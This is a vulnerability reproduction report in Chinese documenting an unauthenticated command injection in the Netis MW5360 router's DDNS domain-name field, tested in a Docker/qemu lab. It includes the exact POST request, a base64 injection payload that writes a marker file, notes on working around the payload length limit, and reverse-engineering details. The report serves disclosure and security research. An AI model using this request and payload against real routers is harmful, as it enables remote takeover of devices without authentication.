# VULN-mw5360-43-cmdinj-ddns-domainname —— Netis MW5360 V1.0.1.7563 未授权 ddnsDomainName 命令注入（cscripts ddns.sh）（复现报告）

## 1. 结论

**复现结果：PASS**

- 目标：Netis Systems MW5360 4G LTE Router，固件 V1.0.1.7563
  （镜像 digest `sha256:5c7166bbbf3e0e7c88cf9bd294a8323d1c5148f0be3089709d6fc4891f413ebc`）
- 漏洞：厂商 `/bin/script/*.sh` 全是指向 `/bin/script/cscripts`（MIPS32-LE ELF，173.2 KB）的
  符号链接。`ddns.sh` 分支 `call_ddns`（0x405350）把 MIB 的 `ddnsDomainName`（oid 0x175）
  不加引号地拼进 `RunSystemCmd("ddnsDaemon dyndns %s:%s %s", username, password, domain)`
  （0x4054c8，格式串 0x422370，`ddns.c` 行 0x29）；`ddnsType == 5` 时是
  `ddnsDaemon noip %s:%s %s`（0x40551c，0x42238c，行 0x2d）。`RunSystemCmd` 最后把格式化后的
  整条字符串交给 `/bin/sh`，一个 `&` 即可断句并执行后续命令 —— **CWE-78**（OS Command
  Injection）。
- 入口：未认证 `POST /cgi-bin/skk_set.cgi`，表单
  `ddns_set=1&ddnsEnabled=1&ddnsType=0&ddnsDomainName=base64(payload)&ddnsUsername=dQ%3D%3D&ddnsPassword=cA%3D%3D&app=ddns&wl_link=0`。
  `ddnsDomainName` 是 type 0x10（base64）字段，表单里提交的是 payload 的 base64。
  `skk_set`（0x419790）→ loop_set（0x4193b4）遍历 setter 表 0x43b2a0（20 字节表项
  `{name, h1, h2, w3, w4}`）；第 43 项 `ddns_set` = {name 0x4281e0 "ddns_set", h1=0, h2=0,
  w3=&ex_ddns, w4=0}（w3 槽 0x43b608 由 R_MIPS_REL32 重定位填入 libapmib 的
  `ex_ddns` 符号，值为字符串 `/bin/script/ddns.sh`，libapmib 0x4d314）。loop_set 写库之后对
  `entry[2]==0 && entry[3]!=0` 的表项组 argv `{entry[3], NULL}` 并调
  `shell_exec`（0x419734 → 0x429c70 PLT thunk → libapmib `shell_exec`）—— 同一请求就执行
  `/bin/script/ddns.sh`。全程不带 Cookie，`skk_get.cgi?mode_name=skk_get&wl_link=0&app=routerState`
  返回 `"login_flag":"0"`。
- 证据：
  - `evidence/VULN-mw5360-43-cmdinj-ddns-domainname.pcap` —— 84 帧，47236 字节，sha256
    `a9f00b206c5fa6f00c3101638021e577ea49dd1fb8394b2aa98b40cc0c90550e`，
    本次运行 nonce `RV-fad9fd68afdf4ef2f85cb304`（PCAP 原始字节中出现 4 次，即 4 个请求的
    `X-Repro-Nonce` 头；全段无 `Cookie:` 头）
  - `poc/vuln-mw5360-43-cmdinj-ddns-domainname.py` —— 独立可跑，末行 `REPRO_VERDICT: PASS ...`
  - 本报告
- CVSS 3.1：`AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:H/A:H` = **9.8 (Critical)**
  （网络可达、无需认证、无需交互；命令以 cgi 进程身份在路由器上执行）

## 2. 前置条件与边界

- **无需认证**：PoC 从始至终不带 Cookie，`skk_get.cgi?...app=routerState` 返回
  `"login_flag":"0"`。`skk_set.cgi` 在默认 MIB 下的未授权可达性与 VULN-mw5360-11（同一
  `skk_set` 入口）一致。
- **无需非默认配置**：容器出厂状态即可触发。`ddnsEnabled` / `ddnsType` 由同一个表单字段
  (`ddnsEnabled=1&ddnsType=0`) 一起写进 MIB，不依赖之前的状态。
- **字段**：`ddnsDomainName` = mib_table oid 0x175，type 0x10（base64，loop_set 先
  Base64decode 再写入），size 0x80。
- **32 字节栈缓冲（payload 长度上限 31）**：`call_ddns` 的栈布局是 ddnsDomainName
  fp+0x3c、ddnsUsername fp+0x5c、ddnsPassword fp+0x7c（相邻间距 0x20）。
  `apmib_get(0x175, fp+0x3c)` 之后紧接着 `apmib_get(0x176, fp+0x5c)`，超过 32 字节的
  domain 会被 username 的 `u` + NUL 截断（实测 33 字节 payload 时 execve 看到
  `.../tmp/r43teu`）。因此 payload 控制在 ≤31 字节：前缀 `x&echo${IFS}Q`、8 位 token、重定向 `>/tmp/r43`
  拼起来（本次 30 字节，即 `x&echo${IFS}Qf85cb304>/tmp/r43`；token = nonce 末 8 位）。
- **nonce 与 token**：REPRO_NONCE 是 27 字符，放不进 32 字节缓冲；payload 用 nonce 末 8 位
  作为 token，完整 nonce 由每个请求的 `X-Repro-Nonce` 头带进 PCAP（repro-verify 的绑定依据）。
- **`&` 而不是 `;`**：lab 里 `ddnsDaemon`（qemu 下）不返回，`;` 之后的 echo 永远轮不到；
  用 `&` 把 ddnsDaemon 放后台，echo 才能跑。
- **lab 的 binfmt 限制（lab 特有，必须披露）**：本镜像容器里 vendor `ddns.sh`（cscripts 的
  ELF，`e_ident[8]=1`）不能被 `/bin/sh` 直接 exec —— qemu-mipsel 的 binfmt_misc magic 要求
  `e_ident[8]=0`，netis.cgi 的 `shell_exec("/bin/script/ddns.sh")` 在本 lab 里以
  exec-format 错误失败。PoC 因此用

      docker exec mw5360_cscr2_3 /hostbin/busybox timeout 12 \
          /qemu-mipsel-static /bin/script/ddns.sh

  直接跑同一个 vendor 脚本（就是 loop_set 0x419734 的 shell_exec 要跑的那一个）。真实设备上
  这一步由 netis.cgi 自己在该 skk_set 请求里经 shell_exec → `system()` 完成，不需要任何容器
  操作。
- **同一 sink 的其它字段（未单列条目）**：`ddnsDaemon dyndns %s:%s %s` 的 username、password
  同样不加引号；`ddnsType == 5` 的 noip 分支同样拼接。本条只动态验证 `ddnsDomainName` 这个
  字段（它没有被 0x20 的密码长度限制卡住）。
- **与已有条目不同根因**：VULN-mw5360-34/35/36 是 cscripts 的 time.sh / password.sh /
  startup.sh；本条是 cscripts 的 `ddns.sh`（call_ddns），sink 格式串
  `ddnsDaemon dyndns %s:%s %s`，字段 ddnsDomainName，触发点是 setter 表 `ddns_set` 表项的
  w3（R_MIPS_REL32 → ex_ddns）。上一轮研判认为 ddns.sh 不可达，是因为只看静态文件里 w3
  槽为 0，没看到它由加载期重定位填入 `ex_ddns`。

## 3. 复现环境

- 镜像 digest：`sha256:5c7166bbbf3e0e7c88cf9bd294a8323d1c5148f0be3089709d6fc4891f413ebc`
  （镜像名按 `docker images` 自发现，tag `:1.0.1.7563`；命名空间前缀按脱敏规则不写出）
- 固件：`MW5360_V1.0.1.7563`，sha256
  `2dd2ebf0a577d1d196d2768bbb4f9a2ba6a52bacbcef6e5729421996c2025f`；`/bin/script/cscripts`
  sha256 `db1785468dd2ac6080c9b3262340c307ce48be49f652bd7eb23dc60b7559f982`
- 容器：`docker run -itdP --name mw5360_cscr2_3 $IMG`，`docker port mw5360_cscr2_3 80/tcp`
  → 宿主端口 56601；`/login.html` 返回 200 后开始
- 观测：容器只 `EXPOSE 80/tcp`，PoC 用
  `docker exec mw5360_cscr2_3 /hostbin/busybox sh -c "cat /tmp/r43"` 读容器内标记文件
  （lab 观测手段，不是漏洞的一部分）

## 4. 可重跑步骤

```bash
KIT=/Users/xuan/SEC/yixuan_skills/vul/kit
export PATH=/Users/xuan/SEC/chat/netis_mw5360_1.0.1.7563_build/work/bin:$PATH

# 1) 全新容器（按 tag 取镜像 ID，避免写出脱敏的命名空间前缀）
IMG=$(docker images --format '{{.ID}} {{.Tag}}' | awk '$2=="1.0.1.7563"{print $1; exit}')
docker run -itdP --name mw5360_cscr2_3 "$IMG"
PORT=$(docker port mw5360_cscr2_3 80/tcp | sed 's/.*://')
curl -s --noproxy '*' -o /dev/null -w '%{http_code}\n' http://127.0.0.1:$PORT/login.html

# 2) 手动跑 PoC（可选）
python3 poc/vuln-mw5360-43-cmdinj-ddns-domainname.py --target http://127.0.0.1:$PORT

# 3) 一体化抓包 + 严格验证（写 MANIFEST 即 PASS）
bash $KIT/scripts/repro-verify.sh poc/vuln-mw5360-43-cmdinj-ddns-domainname.py \
    --target http://127.0.0.1:$PORT --cve VULN-mw5360-43-cmdinj-ddns-domainname \
    --iface lo0 --capture-port $PORT --max-secs 60 --update-manifest
```

## 5. 判定依据（证据）

### 5.1 PCAP

- 文件：`evidence/VULN-mw5360-43-cmdinj-ddns-domainname.pcap`，84 帧，47236 字节
- sha256：`a9f00b206c5fa6f00c3101638021e577ea49dd1fb8394b2aa98b40cc0c90550e`
- nonce：`RV-fad9fd68afdf4ef2f85cb304`，PCAP 原始字节出现 4 次（4 个请求的
  `X-Repro-Nonce` 头；全段无 `Cookie:` 头）
- 请求/响应帧（`tshark -r ... -d tcp.port==56601,http -Y http`）：

```
frame  5  GET  /cgi-bin/skk_get.cgi?mode_name=skk_get&wl_link=0&app=routerState  -> frame 25  200
frame 34  POST /cgi-bin/skk_set.cgi  body=ddns_set=1&ddnsEnabled=1&ddnsType=0&ddnsDomainName=
             ZXhhbXBsZS5jb20%3D&ddnsUsername=dQ%3D%3D&ddnsPassword=cA%3D%3D&app=ddns&wl_link=0
                                                                             -> frame 39  200
frame 48  POST /cgi-bin/skk_set.cgi  body=ddns_set=1&ddnsEnabled=1&ddnsType=0&ddnsDomainName=
             eCZlY2hvJHtJRlN9UWY4NWNiMzA0Pi90bXAvcjQz&ddnsUsername=dQ%3D%3D&ddnsPassword=
             cA%3D%3D&app=ddns&wl_link=0                                     -> frame 53  200
frame 61  GET  /cgi-bin/skk_get.cgi                                          -> frame 81  200
```

- frame 34 的 `ddnsDomainName` 解 base64 是 `example.com`（对照）；frame 48 的
  `ddnsDomainName` 解 base64 是 `x&echo${IFS}Qf85cb304>/tmp/r43`（本次触发 payload）

### 5.2 PoC 输出（本次抓包 run，同 nonce）

```
[PASS] baseline: marker absent / does not contain this run's token: marker=/tmp/r43 content=''
[PASS] unauthenticated: routerState login_flag=0 (no Cookie sent): HTTP 200 login_flag=0
[PASS] control: benign ddnsDomainName=example.com -> SUCCESS, ddns.sh writes no token: HTTP 200 body='["SUCCESS"]' marker=''
[PASS] control: payload stored in MIB but ddns.sh not run -> no token: HTTP 200 body='["SUCCESS"]' marker=''
[PASS] ddnsDomainName in MIB equals the payload (skk_get): HTTP 200 payload_len=30
ddns.sh output tail: '/bin/script/ddns.sh= \n'
[PASS] trigger: ddns.sh ran the injected command - marker contains the token: marker=/tmp/r43 content='Qf85cb304'
REPRO_VERDICT: PASS ...
```

（`ddns.sh output tail` 只打印 argv 调试行 `/bin/script/ddns.sh= `，其余输出在 qemu 下
被重定向到 `/dev/console`，故 tail 里看不到 daemon。）

### 5.3 关键响应 / 产物

- `skk_set.cgi` 两次响应 body 均为 `["SUCCESS"]`（frame 39 / 53）
- 触发后 `skk_get.cgi` 的 JSON 里 `"ddnsDomainName":"eCZlY2hvJHtJRlN9UWY4NWNiMzA0Pi90bXAvcjQz"`
  （= payload 的 base64），`"ddnsEnabled":"1"`，`"ddnsType":"0"` —— 证明提交值确实写进 MIB
  的 ddnsDomainName（oid 0x175），`call_ddns` 再 `apmib_get(0x175)` 读回并送进
  `RunSystemCmd`
- 触发后容器内 `/tmp/r43` 内容为 `Qf85cb304`（= nonce 末 8 位，Q 前缀防 `-` 被 echo 当选项）

### 5.4 静态依据

`/bin/script/cscripts`（MIPS32-LE，基址 0x400000）：

- 脚本分发表 0x43b290（8 字节表项 {name, fn}）：第 25 项 `ddns.sh` → 0x405350（`call_ddns`）
- `call_ddns`（0x405350）：
  - 0x40536c `RunSystemCmd("killall -9 ddnsDaemon > /dev/null 2>&1")`（fmt 0x422340，
    file 0x422368 `ddns.c`，func 0x4223a8 `call_ddns`，行号 0x10）
  - 0x40539c `apmib_get(0x173, fp+0x30)` —— ddnsEnabled（1 字节）
  - 0x4053b0 `apmib_get(0x1f9, fp+0x38)` —— wanNum（1 字节）；wan 表循环
    `apmib_get(0x81fa, fp+0x9c)`，索引字节在 fp+0x9c，检查 fp+0xa4 == 2
  - 0x405428 `ddnsEnabled == 1` 分支 →
    - 0x405444 `apmib_get(0x174, fp+0x34)` —— ddnsType
    - 0x405458 `apmib_get(0x175, fp+0x3c)` —— ddnsDomainName
    - 0x40546c `apmib_get(0x176, fp+0x5c)` —— ddnsUsername
    - 0x405480 `apmib_get(0x177, fp+0x7c)` —— ddnsPassword
    - 0x405488 `ddnsType == 0` → 0x4054c8 `RunSystemCmd(0x422370 = "ddnsDaemon dyndns %s:%s %s",
      username, password, domain)`，行号 0x29
    - 0x4054e0 `ddnsType == 5` → 0x40551c `RunSystemCmd(0x42238c = "ddnsDaemon noip %s:%s %s",
      ...)`，行号 0x2d
  - 参数顺序：0x10($sp)=fp+0x5c（username）、0x14($sp)=fp+0x7c（password）、
    0x18($sp)=fp+0x3c（domain）
- `/bin/netis.cgi.mips`（基址 0x400000）：
  - `skk_set` 0x419790 → 0x4197d0 `jal 0x4193b4`（loop_set）遍历 setter 表 0x43b2a0
    （20 字节表项 {name, h1, h2, w3, w4}）；第 43 项 = {name 0x4281e0 "ddns_set", h1=0,
    h2=0, w3 槽 0x43b608}。0x43b608 上有 R_MIPS_REL32（type 3）重定位，符号 `ex_ddns`
    （libapmib 导出，0x4d314 = 字符串 `/bin/script/ddns.sh`）。请求里带 `ddns_set=1`
    即命中该表项。
  - loop_set 尾段 0x4196c0..0x419734：entry[2]==0 且 entry[3]!=0 → 组
    `argv = {entry[3], NULL}`（fp+0x3c / fp+0x40），0x419734 `jal 0x429c70`；
    0x429c70 是 PLT thunk（GOT 0x43a658，R_MIPS_JUMP_SLOT 符号 `shell_exec`）。
  - 写入 MIB：0x41653c（setTblList）按表单字段名查 libapmib `mib_table`；
    `ddnsDomainName` → oid 0x175，type 0x10（base64），size 0x80。
  - `RunSystemCmd`（netis.cgi GOT 0x43a824）= libapmib 导出，内部 `vsnprintf` 后
    `system()`；`%s` 没有任何引号/转义，`&` 直接断句。
- libapmib `mib_table`（0x49bcc 起，每条 0x44 字节）：0x173 ddnsEnabled size 1；
  0x174 ddnsType size 1；0x175 ddnsDomainName type 0x10 size 0x80；
  0x176 ddnsUsername type 0x10 size 0x20；0x177 ddnsPassword type 0x10 size 0x20；
  0x1f9 wanNum size 1；0x81fa wan type 0x12 size 0x398。

## 6. 对照与判定标准

| 步骤 | 输入 | 预期 | 实测 |
|---|---|---|---|
| 基线 | 读 `/tmp/r43` | 不含本次 token | 空（文件不存在） |
| 未登录态 | `GET skk_get.cgi?...routerState` | `login_flag=0` | `login_flag=0` |
| 对照 1 | `ddns_set=1&ddnsEnabled=1&ddnsType=0&ddnsDomainName=base64(example.com)` → 跑 ddns.sh | `["SUCCESS"]`，无 token 落盘 | `["SUCCESS"]`，marker 空 |
| 对照 2 | 同一 POST 换成 payload，但不跑 ddns.sh | `["SUCCESS"]`，无 token 落盘 | `["SUCCESS"]`，marker 空 |
| 字段确认 | `GET skk_get.cgi` | `ddnsDomainName` == base64(payload) | 命中 |
| 触发 | 跑 ddns.sh（qemu 直接调用） | `/tmp/r43` 含本次 token | `Qf85cb304` |

判定：同时满足「对照不落 token + 触发后 `/tmp/r43` 含本次 token + PCAP 含本次 nonce」
→ PASS（repro-verify 严格判读，exit 0）。

## 7. 没测 / 未成功的部分（如实边界）

- **未测真实设备**：只在本 Docker lab（qemu-mipsel-static 11.1.2）上验证；真机上
  `ddnsDaemon` 的实际行为（是否把域名解析成请求、会不会因为 DNS 失败而退出）未测。
- **触发步骤在 lab 由 PoC 代跑 vendor 脚本**（binfmt 限制，见 §2）；真机上由 netis.cgi 的
  loop_set 在同一请求内经 `shell_exec("/bin/script/ddns.sh")` 完成。
- **payload 长度受 32 字节栈缓冲限制**（≤31）：更长的命令需要用 username/password 字段
  （同样不加引号）或 `$IFS` 以外的拼接手法，本条未展开。
- **ddnsType==5 的 noip 分支**（0x40551c）只做静态确认，未动态触发（同一 sink、同一字段）。
- **未穷举 cscripts 其它 subcommand 的其它字段**（filter/samba/qos 等见研判记录）。
- **未测认证态**（带 session 的请求）以及 `skk_set` 其它表项是否同样可达。
- **未测 MIB 持久化**（apmib 保存到 flash）对重启后行为的影响。

## 8. 参考

- 静态工具：`agents/cscr2/`（capstone 脚本：dump_tables.py、csd.py、netis_relocs.py、
  mibtable.py、dump_setter.py）
- 同固件其他交付：`REPORT-VULN-mw5360-34-cmdinj-ntpservip.md`、
  `REPORT-VULN-mw5360-35-cmdinj-password-chpasswd.md`、
  `REPORT-VULN-mw5360-36-cmdinj-devicename-hostname.md`（同轮 cscripts 注入）、
  `REPORT-VULN-mw5360-11-unauth-passwd-change.md`（同 skk_set 未授权入口）
